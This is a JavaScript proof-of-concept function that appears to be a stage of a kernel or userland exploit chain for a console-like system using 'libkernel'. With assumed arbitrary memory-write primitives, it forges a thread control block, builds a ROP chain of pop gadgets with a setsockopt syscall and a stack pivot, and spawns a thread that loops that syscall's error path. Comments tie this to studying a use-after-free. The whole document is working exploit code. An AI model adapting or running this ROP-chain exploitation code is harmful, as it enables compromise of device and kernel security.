// Isolate the loop thread's syscall ERROR path.
// Thread loops setsockopt(0x7f, ...) => EBADF each time, so the libkernel
// error handler runs every iteration with the stage TLS. No socket, no join,
// no leave, no UAF.
function poc_run(){
  const b=Number(native_context.targets.errno_fn)-OFFSETS.lk_errno,t=native_context.targets,w=(a,v)=>write64(a,v);
  const m=(n)=>{const p=malloc(n);for(let i=0;i<n;i++)write8(p+i,0);return p;};
  const mf=m(0x98);
  const st=m(0x800),ct=m(8),pt=m(8),tl=m(0x400),ts=m(0x10);
  w(tl+0x10,tl+0x200);   // fake TCB: __error returns tcb+0x188 inside the stage
  w(ts,0);w(ts+8,50000000);
  const H=st+0x400;let i=0;const e=(x)=>{w(H+i*8,x);i++;};const pr=(g,x)=>{e(g);e(x);};
  pr(t.pop_rax,0x69);pr(t.pop_rdi,0x7f);pr(t.pop_rsi,41);pr(t.pop_rdx,74);pr(t.pop_rcx,mf);pr(t.pop_r8,0x98);pr(t.pop_r9,0);
  e(t.syscall_wrapper);e(t.pop_rsp);e(H);
  const p=m(0x68);w(p,t.pop_rax);w(p+0x10,st);w(p+0x18,0x400);w(p+0x20,tl);w(p+0x30,ct);w(p+0x38,pt);
  globalThis.PROBE_OUTPUTS=[{tag:'ctid',addr:ct,length:8},{tag:'ptid',addr:pt,length:8}];
  return [
    {address:b+0x1d470,args:[p,0x68],tag:'thr'},
    {rax:SYSCALL.nanosleep,address:t.syscall_wrapper,args:[ts,0,0,0,0,0],tag:'s50'},
    {address:native_context.targets.errno_fn,args:[],tag:'errno'}
  ];
}
